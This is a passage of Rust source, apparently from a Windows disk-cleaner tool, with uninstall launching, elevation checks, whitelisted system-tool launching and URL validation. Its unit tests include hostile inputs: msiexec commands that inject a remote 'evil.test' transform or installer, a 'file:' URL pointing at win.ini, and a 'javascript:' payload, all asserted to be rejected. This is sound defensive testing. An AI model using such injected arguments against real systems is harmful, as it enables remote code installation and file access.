    if let Some(appid) = app_id.strip_prefix("steam:") {
        if !appid.is_empty() && appid.bytes().all(|b| b.is_ascii_digit()) {
            let url = format!("steam://uninstall/{}", appid);
            shell_open_url_or_runas("open", &url, "")?;
            return Ok("已唤起 Steam 官方卸载弹窗，完成后点击「刷新」即可更新列表。".into());
        }
        return Err("无效的 Steam 应用编号".into());
    }
    let Some(rest) = app_id.strip_prefix("reg:") else {
        return Err("该软件不支持直接调起卸载，请在其所属平台或系统「设置 → 应用」中卸载".into());
    };
    let mut found: Option<(String, String)> = None;
    enum_uninstall_tagged(&mut |tag, sub, subkey_name| {
        if found.is_some() {
            return;
        }
        let cur_id = format!("{}:{}", tag, subkey_name);
        if cur_id == rest {
            let name = read_str(sub, "DisplayName").trim().to_string();
            if let Some((cmd, _)) = resolve_uninstall_command(sub, subkey_name) {
                found = Some((name, cmd));
            }
        }
    });
    let Some((name, raw_cmd)) = found else {
        return Err("未在系统安装列表中找到该软件（可能已经卸载），请点击刷新".into());
    };
    let (exe, args) = split_uninstall_command(&raw_cmd)?;
    use std::os::windows::process::CommandExt;
    let mut cmd = std::process::Command::new(&exe);
    if !args.is_empty() {
        cmd.raw_arg(&args);
    }
    match cmd.spawn() {
        Ok(_) => Ok(format!("已启动「{}」的官方卸载向导，卸载完成后点击「刷新」更新列表。", name)),
        Err(e) if e.raw_os_error() == Some(740) => {
            shell_open_url_or_runas("runas", &exe, &args)?;
            Ok(format!("已通过管理员权限启动「{}」的官方卸载向导，完成后点击「刷新」。", name))
        }
        Err(e) => Err(format!("无法启动卸载程序：{e}")),
    }
}

/// 检测当前进程令牌是否已处于管理员提升状态（失败时保守返回 false）
pub fn is_elevated() -> bool {
    use windows::Win32::Foundation::{CloseHandle, HANDLE};
    use windows::Win32::Security::{
        GetTokenInformation, TokenElevation, TOKEN_ELEVATION, TOKEN_QUERY,
    };
    use windows::Win32::System::Threading::{GetCurrentProcess, OpenProcessToken};
    let mut token = HANDLE::default();
    let opened = unsafe { OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &mut token) };
    if opened.is_err() || token.is_invalid() {
        return false;
    }
    let mut elev = TOKEN_ELEVATION { TokenIsElevated: 0 };
    let mut ret_len: u32 = 0;
    let queried = unsafe {
        GetTokenInformation(
            token,
            TokenElevation,
            Some(&mut elev as *mut _ as *mut std::ffi::c_void),
            std::mem::size_of::<TOKEN_ELEVATION>() as u32,
            &mut ret_len,
        )
    };
    unsafe {
        let _ = CloseHandle(token);
    }
    queried.is_ok() && elev.TokenIsElevated != 0
}

/// 以管理员身份重新拉起当前可执行文件（用户取消 UAC 时返回 Err，原窗口保持不变）
pub fn relaunch_as_admin() -> Result<(), String> {
    let exe = std::env::current_exe().map_err(|e| e.to_string())?;
    let exe_str = exe.to_string_lossy().to_string();
    shell_open_url_or_runas("runas", &exe_str, "")
}

/// 严格按白名单启动 Windows 官方存储/性能设置界面（绝不接受前端传入任意可执行路径或参数）
pub fn open_system_tool(tool_id: &str) -> Result<String, String> {
    let sys_root = std::env::var("SystemRoot").unwrap_or_else(|_| r"C:\Windows".into());
    match tool_id {
        "virtual_memory" => {
            let exe = format!(r"{}\System32\SystemPropertiesPerformance.exe", sys_root);
            shell_open_url_or_runas("open", &exe, "")?;
            Ok("已打开「性能选项」，切换到「高级 → 虚拟内存 → 更改」即可调整。".into())
        }
        "system_protection" => {
            let exe = format!(r"{}\System32\SystemPropertiesProtection.exe", sys_root);
            shell_open_url_or_runas("open", &exe, "")?;
            Ok("已打开「系统保护」，选中 C 盘点击「配置」即可查看或调整还原点上限。".into())
        }
        "cleanmgr" => {
            let exe = format!(r"{}\System32\cleanmgr.exe", sys_root);
            shell_open_url_or_runas("open", &exe, "/d C")?;
            Ok("已打开 Windows 磁盘清理，建议点击左下角「清理系统文件」查看旧更新残留。".into())
        }
        "storage_sense" => {
            shell_open_url_or_runas("open", "ms-settings:storagesense", "")?;
            Ok("已打开 Windows「存储感知」设置。".into())
        }
        "installed_apps" => {
            shell_open_url_or_runas("open", "ms-settings:appsfeatures", "")?;
            Ok("已打开 Windows「已安装的应用」设置。".into())
        }
        "this_pc" => {
            shell_open_url_or_runas("open", "explorer.exe", "shell:MyComputerFolder")?;
            Ok("已打开「此电脑」。".into())
        }
        "screenshot" => {
            shell_open_url_or_runas("open", "ms-screenclip:", "")?;
            Ok("已唤起系统截图工具。".into())
        }
        _ => Err("不支持的系统工具入口".into()),
    }
}

/// 严格校验并打开 http/https 外部网页链接（拒绝 file:/javascript:/cmd 等任意协议）
pub fn open_http_url(raw: &str) -> Result<(), String> {
    let url = raw.trim();
    if url.is_empty() || url.len() > 2048 {
        return Err("链接地址无效".into());
    }
    let low = url.to_ascii_lowercase();
    if !low.starts_with("https://") && !low.starts_with("http://") {
        return Err("出于安全考虑，仅支持打开 http/https 网页链接".into());
    }
    if url
        .chars()
        .any(|c| c.is_control() || c.is_whitespace() || matches!(c, '"' | '\'' | '<' | '>' | '`'))
    {
        return Err("链接包含非法字符，已拒绝打开".into());
    }
    shell_open_url_or_runas("open", url, "")
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn rb_struct_size_matches_windows_abi() {
        assert_eq!(std::mem::size_of::<ShQueryRbInfo>(), 24);
    }

    #[test]
    fn msiexec_install_flag_rewrites_to_uninstall() {
        let (exe, args) = split_uninstall_command("MsiExec.exe /I{12345678-1234-1234-1234-1234567890AB}").unwrap();
        assert!(exe.to_ascii_lowercase().ends_with(r"\system32\msiexec.exe"));
        assert_eq!(args, "/X{12345678-1234-1234-1234-1234567890AB}");

        // 附加参数/URL 注入必须被剥离或拒绝
        let (_, clean_args) = split_uninstall_command(
            "msiexec.exe /I{12345678-1234-1234-1234-1234567890AB} /qn TRANSFORMS=http://evil.test/x.mst",
        )
        .unwrap();
        assert_eq!(clean_args, "/X{12345678-1234-1234-1234-1234567890AB}");
        assert!(split_uninstall_command("msiexec.exe /i http://evil.test/app.msi").is_err());
    }

    #[test]
    fn anticheat_is_blocked_from_move_and_guid_checked() {
        assert!(high_risk_move_app_reason(r"C:\Program Files\AntiCheatExpert").is_some());
        assert!(high_risk_move_app_reason(r"C:\Program Files\Riot Vanguard").is_some());
        assert!(high_risk_move_app_reason(r"C:\Program Files\Blender Foundation").is_none());
        assert!(is_braced_guid("{12345678-1234-1234-1234-1234567890AB}"));
        assert!(!is_braced_guid("{not-a-valid-guid}"));
        assert!(open_http_url("file:///C:/Windows/win.ini").is_err());
        assert!(open_http_url("javascript:alert(1)").is_err());
    }

    #[test]
    fn unquoted_uninstall_exe_with_spaces_is_preserved() {
        let dir = std::env::temp_dir().join(format!("cleaner uninst test {}", crate::util::random_token_hex()));
        std::fs::create_dir_all(&dir).unwrap();
        let exe_path = dir.join("uninstall.exe");
        std::fs::write(&exe_path, b"MZ").unwrap();
        let raw = exe_path.to_string_lossy().to_string();
        let (exe, args) = split_uninstall_command(&raw).unwrap();
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(exe, raw);
        assert!(args.is_empty());
    }
}
